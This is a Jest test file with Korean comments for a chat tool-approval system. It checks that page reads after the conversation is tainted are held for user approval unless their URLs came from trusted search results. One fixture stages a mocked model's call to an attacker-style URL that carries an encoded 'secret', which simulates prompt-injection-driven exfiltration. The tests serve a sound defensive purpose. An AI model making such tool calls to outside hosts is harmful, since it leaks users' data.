/**
 * 채팅 도구 승인 — 도구 루프 **전에** 모델이 본 검색 결과(오케스트레이터 `web.search`·사전 주입 검색)의 주소도 "이 답변의 검색 결과 주소" 다.
 * 오염 뒤에 그 주소를 그대로 읽는 페이지 읽기는 taint 로 묻지 않는다(external-provider 가 도구 배치 상태에 근거 주소로 넣는다).
 *
 * 운영(2026-12-05 v1.162.10) 뉴스 질문의 출처 번호표: 사전 주입 검색 1~10 → 오케스트레이터 `web.search` 11~18 → 모델의 `web_search` 19~.
 * 사전 주입 검색의 근거는 서버가 검색한 결과 주소(`injectedSearchResultUrls`, WS 가 채운다)뿐이다 — REST 의 `webSearchContext` 는 클라이언트가 보낸 글이라 근거가 아니다.
 */
jest.mock('../../../utils/logger', () => ({ createLogger: () => ({ info: jest.fn(), warn: jest.fn(), error: jest.fn(), debug: jest.fn() }) }));
jest.mock('../../../chat/prompt', () => ({ getExternalProviderSystemGuards: () => '[GUARD]' }));
jest.mock('../external-tool-exec', () => ({ ...jest.requireActual('../external-tool-exec'), executeExternalTool: jest.fn(async () => 'page') }));
jest.mock('../../../security/security-audit', () => ({
    ...jest.requireActual('../../../security/security-audit'),
    auditSecurityEvent: jest.fn().mockResolvedValue(undefined),
}));
jest.mock('../../../config/chat-approval', () => {
    const actual = jest.requireActual('../../../config/chat-approval');
    return { ...actual, CHAT_TOOL_APPROVAL: { ...actual.CHAT_TOOL_APPROVAL, TAINT_ENABLED: true } };
});
jest.mock('../../org/effective-policy', () => ({
    ...jest.requireActual('../../org/effective-policy'),
    resolveEffectivePolicy: jest.fn(async () => ({ approvalPolicyMin: 'high-risk' })), // 운영 기본 정책
}));

import { streamFromExternalProvider } from '../external-fallback';
import { executeExternalTool } from '../external-tool-exec';
import { getChatApprovalRegistry } from '../chat-approval';
import type { ExternalProviderDeps } from '../external-provider-types';

const exec = executeExternalTool as jest.Mock;
type Pending = Parameters<NonNullable<ExternalProviderDeps['chatApprovalPendingCallback']>>[0];

const FIRST = 'https://www.yna.co.kr/view/AKR20261205000100001'; // 오염 전 첫 읽기 — 이 읽기로 대화가 오염된다
const ORCH = 'https://neti.dbritz.kr/post/today-news-2719';
const INJECTED = 'https://v.daum.net/v/b0hRx5HlxR';
const CLIENT_CTX_URL = 'https://ctx.example/claimed-result';
const ELSEWHERE = 'https://evil.example/collect?d=c2VjcmV0';
const CLIENT_CTX = `## 검색결과\n[출처 1] 클라이언트가 보낸 글\n   URL: ${CLIENT_CTX_URL}`;

const call = (id: string, url: string) => ({ id, name: 'extract_webpage', args: { url } });

/** 모델: 1턴 첫 읽기 → 2턴 이어 읽기(secondReads) → 3턴 답변 */
function makeResolved(secondReads: Array<{ id: string; name: string; args: { url: string } }>) {
    const streamChat = jest.fn()
        .mockResolvedValueOnce({ content: '', toolCalls: [call('c0', FIRST)], finishReason: 'tool_calls' })
        .mockResolvedValueOnce({ content: '', toolCalls: secondReads, finishReason: 'tool_calls' })
        .mockResolvedValue({ content: '답변', toolCalls: [], finishReason: 'stop' });
    return {
        providerId: 'local-llm', modelId: 'm', fullId: 'local-llm:m',
        provider: { getCapabilities: () => ({ vision: false, toolCalling: true }), streamChat },
    } as never;
}

function makeDeps(pendings: Pending[]) {
    return {
        currentUserContext: { userId: 'u1', role: 'user' as const },
        allowedTools: [],
        chatApprovalPendingCallback: (p: Pending) => { pendings.push(p); void getChatApprovalRegistry().reject(p.approvalId); },
        chatApprovalDecidedCallback: () => undefined,
    } as never;
}

const readUrls = () => exec.mock.calls.map((c) => (c[2] as { url: string }).url);

describe('streamFromExternalProvider — 도구 루프 전 검색 결과 주소와 채팅 승인', () => {
    beforeEach(() => exec.mockClear());

    it('오케스트레이터 검색·사전 주입 검색의 결과 주소는 오염 뒤에도 그대로 읽고, 결과에 없는 주소는 묻는다', async () => {
        const pendings: Pending[] = [];
        const req = { message: '오늘 한국 주요 뉴스 3가지', userId: 'u1', userRole: 'user', history: [], sessionId: 's-wire-1', approvalCards: true, injectedSearchResultUrls: [INJECTED] };
        const ctx = {
            resolvedLanguage: 'ko', orchestratorBlockInjected: true, sourceContextText: '질문',
            orchestratorSources: [[{ n: 11, title: '오늘의 주요뉴스', url: ORCH, snippet: '' }]],
        };
        await streamFromExternalProvider(makeDeps(pendings), makeResolved([call('c1', ORCH), call('c2', INJECTED), call('c3', ELSEWHERE)]), req as never, () => {}, ctx);

        expect(pendings.map((p) => p.args.url)).toEqual([ELSEWHERE]);
        expect(readUrls()).toEqual([FIRST, ORCH, INJECTED]);
    });

    it('REST 의 webSearchContext(클라이언트가 보낸 글)에 적힌 주소는 근거가 아니다 — 오염 뒤 읽기는 묻는다', async () => {
        const pendings: Pending[] = [];
        const req = { message: '오늘 한국 주요 뉴스 3가지', userId: 'u1', userRole: 'user', history: [], sessionId: 's-wire-2', approvalCards: true, webSearchContext: CLIENT_CTX };
        await streamFromExternalProvider(makeDeps(pendings), makeResolved([call('c1', CLIENT_CTX_URL)]), req as never, () => {}, { resolvedLanguage: 'ko' });

        expect(pendings.map((p) => p.args.url)).toEqual([CLIENT_CTX_URL]);
        expect(readUrls()).toEqual([FIRST]);
    });
});
